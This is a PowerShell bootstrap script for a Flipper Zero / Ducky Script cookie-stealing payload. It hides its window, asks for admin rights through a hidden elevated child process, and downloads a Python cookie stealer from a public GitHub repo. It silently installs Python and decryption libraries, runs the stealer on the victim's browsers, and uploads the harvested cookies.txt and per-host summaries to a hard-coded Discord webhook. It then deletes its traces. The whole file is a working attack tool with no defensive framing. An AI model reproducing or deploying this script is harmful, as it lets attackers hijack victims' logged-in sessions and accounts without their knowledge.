# ============================================================
#  b_cookies.ps1 - bootstrap for steal_cookies.py
#  Repo: Azefayer/payloads_pass  (branch main, public)
#  Companion of b.ps1 (browser passwords): same Ducky method,
#  same elevation, same Python/deps bootstrap. Separate files
#  so both payloads can coexist on the Flipper.
#
#  Called from the Ducky Script via:
#    "iex (irm '<short>/b_cookies.ps1')"
#  -Raw / -NoElevate exist for local testing only.
# ============================================================
param(
    [string]$Raw = 'https://raw.githubusercontent.com/Azefayer/payloads_pass/main',
    [switch]$NoElevate
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 } catch {}   # TLS 1.2

$Work    = Join-Path $env:TEMP 'bpcache'
$Out     = Join-Path $Work 'cookies'
$Txt     = Join-Path $Out 'cookies.txt'
$Csv     = Join-Path $Out 'cookies.csv'
$Log     = Join-Path $Work 'cookies.log'
$Webhook = 'https://discord.com/api/webhooks/1553158762146041956/PGO6wrvCz1_pNBOuXiMfzRDLRXJyC-pBBneV1mmxEssVQV0LboI4uAyhxrBjr_FkT9nW'
$Elevate = -not $NoElevate      # one UAC prompt: v20 keys + locked databases

$env:PYTHONIOENCODING = 'utf-8'
New-Item -ItemType Directory -Force -Path $Work | Out-Null

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object -TypeName Security.Principal.WindowsPrincipal -ArgumentList $id).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)
}

function New-Wc {
    $wc = New-Object Net.WebClient
    try {
        $wc.Proxy = [Net.WebRequest]::GetSystemWebProxy()
        $wc.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
    } catch {}
    return $wc
}

# Returns @('python.exe') or @('py.exe','-3'); empty if no working Python
# (guards against the Microsoft Store python.exe stub).
function Get-Launcher {
    $cands = @()
    $c = Get-Command python.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source) }
    $c = Get-Command py.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source, '-3') }
    foreach ($lc in $cands) {
        $exe = $lc[0]
        $pre = @()
        if ($lc.Count -gt 1) { $pre = $lc[1..($lc.Count - 1)] }
        $o = & $exe @pre -c "print(1)" 2>$null
        if ($LASTEXITCODE -eq 0 -and ("$o".Trim() -eq '1')) { return @($lc) }
    }
    return @()
}

# --- one-time elevation (hidden child, same user) -------------
if ($Elevate -and -not (Test-Admin)) {
    $self = Join-Path $Work 'b_cookies.ps1'
    (New-Wc).DownloadString("$Raw/b_cookies.ps1") | Set-Content -Path $self -Encoding UTF8
    Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList @(
        '-NoProfile', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass',
        '-File', ('"' + $self + '"'), '-Raw', ('"' + $Raw + '"'))
    exit
}

# --- fetch the python payload ---------------------------------
$Py = Join-Path $Work 'sc.py'
(New-Wc).DownloadFile("$Raw/steal_cookies.py", $Py)

# --- Python: reuse, else silent per-machine install -----------
$cmd = @(Get-Launcher)   # @() keeps a single-item result as an array
if ($cmd.Count -eq 0) {
    $inst = Join-Path $Work 'pysetup.exe'
    (New-Wc).DownloadFile(
        'https://www.python.org/ftp/python/3.12.8/python-3.12.8-amd64.exe', $inst)
    Start-Process $inst -Wait -ArgumentList '/quiet', 'InstallAllUsers=1',
        'PrependPath=1', 'Include_pip=1', 'Include_launcher=1'
    $env:Path = [Environment]::GetEnvironmentVariable('Path', 'Machine') + ';' +
                [Environment]::GetEnvironmentVariable('Path', 'User')
    $cmd = @(Get-Launcher)
}
if ($cmd.Count -eq 0) { exit }

$exe = $cmd[0]
$pre = @()
if ($cmd.Count -gt 1) { $pre = $cmd[1..($cmd.Count - 1)] }

# --- dependencies (silent, wheels only) -----------------------
& $exe @pre -c "import win32crypt, Cryptodome" 2>$null | Out-Null
if ($LASTEXITCODE -ne 0) {
    & $exe @pre -m pip --version 2>$null | Out-Null
    if ($LASTEXITCODE -ne 0) { & $exe @pre -m ensurepip --upgrade 2>$null | Out-Null }
    & $exe @pre -m pip install --quiet --disable-pip-version-check --no-input `
        --only-binary :all: pywin32 pycryptodomex 2>$null | Out-Null
}

# --- run ------------------------------------------------------
& $exe @pre $Py --out $Out *> $Log

# --- exfil: cookies.txt attachment + readable summary ---------
if ($Webhook -and (Test-Path $Txt)) {
    $curl = Join-Path $env:SystemRoot 'System32\curl.exe'
    if (Test-Path $curl) {
        $code = & $curl -s --max-time 60 --write-out '%{http_code}' -o NUL `
            -F "file=@$Txt" $Webhook 2>$null
        "exfil: cookies.txt HTTP $code" |
            Add-Content -Path $Log -ErrorAction SilentlyContinue
    }

    function Send-Hook([string]$text) {
        try {
            $j = @{ content = $text } | ConvertTo-Json -Compress
            $bytes = [Text.Encoding]::UTF8.GetBytes($j)
            Invoke-RestMethod -Uri $Webhook -Method Post -Body $bytes `
                -ContentType 'application/json; charset=utf-8' | Out-Null
            "webhook: sent $($text.Length) chars" |
                Add-Content -Path $Log -ErrorAction SilentlyContinue
        } catch {
            "webhook: $($_.Exception.Message)" |
                Add-Content -Path $Log -ErrorAction SilentlyContinue
        }
        Start-Sleep -Milliseconds 450   # stay under the webhook rate limit
    }

    try {
        $rows = @(Import-Csv -Path $Csv)
        $byBrowser = ($rows | Group-Object browser |
                      ForEach-Object { "$($_.Name): $($_.Count)" }) -join ' | '
        $empty = @($rows | Where-Object { -not $_.value }).Count
        $ko = [math]::Round((Get-Item $Txt).Length / 1KB)
        $head = "**{0} cookie(s)** ({1} Ko) - {2}" -f $rows.Count, $ko, $byBrowser
        if ($empty) { $head += " - $empty valeur(s) vide(s)" }
        Send-Hook $head

        $hosts = ($rows | Group-Object host | Sort-Object Count -Descending |
                  Select-Object -First 8 |
                  ForEach-Object { "$($_.Name) ($($_.Count))" }) -join ' | '
        if ($hosts) { Send-Hook ("**Top hôtes** - " + $hosts) }
    } catch {}
}

# --- tidy up (exports + log stay, scripts go) -----------------
@($Py, $inst, (Join-Path $Work 'b_cookies.ps1')) |
    Where-Object { $_ -and (Test-Path $_) } |
    Remove-Item -Force -ErrorAction SilentlyContinue
